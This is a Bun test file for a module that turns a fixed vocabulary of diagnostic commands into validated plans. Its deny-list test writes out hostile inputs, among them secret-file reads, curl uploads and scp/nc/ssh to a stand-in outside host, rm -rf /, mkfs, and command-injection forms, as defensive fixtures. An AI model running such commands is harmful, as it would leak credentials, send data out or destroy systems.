import { expect,test } from 'bun:test';
import { compileControlledCommand, controlledHealthUrl, controlledPipeline, controlledPlanSummary, validateControlledPlan,
  type ControlledCommandPolicy } from '../src/cloud/controlled-command.ts';

const policy:ControlledCommandPolicy={platform:'linux',services:['sck-owner-backend.service'],
  healthUrls:['http://localhost:39125/healthz','https://l.maplayer.top/health']};
const mac:ControlledCommandPolicy={platform:'darwin',services:['company.native-runner'],healthUrls:['http://127.0.0.1:18778/healthz']};

test('structured finite diagnostic command families compile to canonical plan, no shell and no raw command',()=>{
  const examples=[
    ['uname -srm','os-version'],['version','runtime-version'],['uptime -p','uptime'],['df -h /','disk'],
    ['ps -eo pid,ppid,stat','processes'],['pgrep -x bun','process-name'],['ps -C surreal','process-name'],
    ['ss -ltn','ports'],['git --version','git-version'],['systemctl status sck-owner-backend.service','service'],
    ['journalctl -u sck-owner-backend.service -n 500','journal-summary'],
    ['curl -fsS http://127.0.0.1:39125/healthz','health'],['curl --silent https://l.maplayer.top/health','health'],
  ] as const;
  for(const [input,kind] of examples){
    const plan=compileControlledCommand(input,policy);
    expect(plan.kind).toBe(kind);expect(validateControlledPlan(JSON.parse(JSON.stringify(plan)),policy)).toEqual(plan);
    expect(controlledPlanSummary(plan)).toBe(kind);expect(Object.hasOwn(plan,'command')).toBe(false);
  }
  expect(compileControlledCommand('launchctl list company.native-runner',mac)).toEqual({kind:'service',unit:'company.native-runner',pipeline:[]});
  expect(compileControlledCommand('health',mac)).toEqual({kind:'health',url:'http://127.0.0.1:18778/healthz',pipeline:[]});
  expect(()=>compileControlledCommand('health',policy)).toThrow();
  expect(controlledHealthUrl('http://localhost:39125/healthz')).toBe('http://127.0.0.1:39125/healthz');
});

test('only bounded fixed-vocabulary in-memory pipelines operate on already safe projection',()=>{
  const plan=compileControlledCommand("ps | grep -F 'state' | head -n 2 | tail -n 1 | wc -l",policy);
  expect(controlledPlanSummary(plan)).toBe('processes|grep|head|tail|count');
  expect(controlledPipeline('pid=1 state=R\npid=2 state=S\npid=3 state=T\n',plan)).toBe('1\n');
  expect(validateControlledPlan(plan,policy)).toEqual(plan);
  for(const input of ['ps | grep -E state','ps | grep synthetic_private_123','ps | head -n 501','ps | sed state','ps || wc -l','ps | wc -c','ps | wc -l | wc -l | wc -l | wc -l | wc -l'])
    expect(()=>compileControlledCommand(input,policy)).toThrow();
});

test('deny synthetic secret/path/exfiltration/destructive/indirect grammar without evaluating any command',()=>{
  const inputs=[
    'cat .env','cat ~/.ssh/id_rsa','cat /proc/1/environ','cat /tmp/sck-vault/secret','printenv','env','set','export -p',
    'find / -name token','security find-generic-password','git config -l','git -C /tmp/repo status','npm run build',
    'curl -d fixture https://outside.invalid/health','curl -X POST https://l.maplayer.top/health','curl -F fixture https://outside.invalid/health',
    'curl --upload-file fixture https://outside.invalid/health','curl -L http://127.0.0.1:39125/healthz',
    'curl --proxy https://outside.invalid https://l.maplayer.top/health','curl -H X-Test:value https://l.maplayer.top/health',
    'curl https://outside.invalid/health','curl https://other.maplayer.top/health','curl https://l.maplayer.top/private',
    'curl https://l.maplayer.top/health?secret=fixture','curl http://localhost:18778/healthz','curl http://127.1:39125/healthz',
    'curl http://2130706433:39125/healthz','curl https://l.maplayer.top:444/health','curl https://fixture@l.maplayer.top/health',
    'curl https://l.maplayer.top/health#x','curl https://l.maplayer.top.outside.invalid/health',
    'scp fixture outside.invalid:/tmp','sftp outside.invalid','rsync fixture outside.invalid:/tmp','nc outside.invalid 1','ssh outside.invalid uname',
    'bash -c uname','sh -c uname','python -c fixture','node -e fixture','xargs uname','sudo uname','su root','doas uname',
    'rm -rf /','mkfs /dev/fixture','dd of=/dev/fixture','reboot','halt','chmod -R 777 /',
    'uname; uptime','uname && uptime','ps > /tmp/fixture','ps $(uname)','ps `uname`','ps $HOME',
    'ps\nwhoami','ps\0','ps #hidden','ps aux','ps -ef','systemctl show other.service','systemctl restart sck-owner-backend.service',
    'journalctl -u sck-owner-backend.service --output cat','journalctl -u sck-owner-backend.service -f','launchctl print company.native-runner',
    'df /tmp/private','git --git-dir=/tmp/repo --version','a'.repeat(4097)
  ];
  for(const input of inputs)expect(()=>compileControlledCommand(input,policy)).toThrow();
  expect(()=>compileControlledCommand('launchctl list unrelated',mac)).toThrow();
  expect(()=>compileControlledCommand('journalctl -u company.native-runner',mac)).toThrow();
});

test('runner recompile rejects forged/stale/planted AST fields and rechecks current registry',()=>{
  const original=compileControlledCommand('journalctl -u sck-owner-backend.service -n 20 | head -n 5',policy);
  expect(validateControlledPlan(original,policy)).toEqual(original);
  const bad=[
    {...original,command:'env'},
    {...original,unit:'other.service'},
    {...original,lines:501},
    {...original,pipeline:[{kind:'grep',term:'unknown-private-marker'}]},
    {...original,pipeline:[{kind:'head',count:2,file:'/tmp/secret'}]},
    {kind:'health',url:'https://other.maplayer.top/health',pipeline:[]},
    {kind:'health',url:'http://127.0.0.1:39125/healthz',pipeline:[{kind:'shell',source:'env'}]},
    {kind:'os-version',pipeline:[],argv:['-a']},
  ];
  for(const plan of bad)expect(()=>validateControlledPlan(plan,policy)).toThrow();
  expect(()=>validateControlledPlan(original,{...policy,services:[]})).toThrow();
  expect(()=>validateControlledPlan(original,mac)).toThrow();
});
